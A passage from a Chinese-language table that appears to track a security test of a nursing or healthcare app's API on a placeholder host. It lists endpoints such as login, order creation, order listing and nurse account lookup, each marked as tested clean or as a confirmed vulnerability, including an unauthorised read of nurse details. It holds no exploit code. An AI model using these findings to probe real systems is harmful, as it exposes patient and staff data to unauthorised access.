| API域组件暴露面探测（Actuator/Druid/Swagger/备份文件） | target4.example.com/youhu360/ | 已测试无漏洞 | 2 |
| 首页服务分类与轮播加载 | getBannerListForUser + getServiceTypeListByHZtestNew1 | 已测试无漏洞 | 4 |
| 健康页家庭医生与联系人数据加载 | app/patient 相关接口（健康页数据加载） | 已测试无漏洞 | 4 |
| 订单列表查看（getOrderListByUserId） | getOrderListByUserId | 已确认漏洞 | 5 |
| 取消订单（userCancelOrder） | userCancelOrder | 已测试无漏洞 | 4 |
| 订单支付（微信预支付） | getWeixinPrepayId 等支付接口 | 已测试无漏洞 | 11 |
| 护士账户详情越权读取（appNurse/info） | app/nurse/appNurse/info/{nurseId} | 已确认漏洞 | 2 |
| 创建订单（saveOrderForManyService） | saveOrderForManyService | 已确认漏洞 | 7 |
| 用户登录链路（userWXLoginInfo/userLogin） | app/patient/user/userLogin | 已确认漏洞 | 4 |
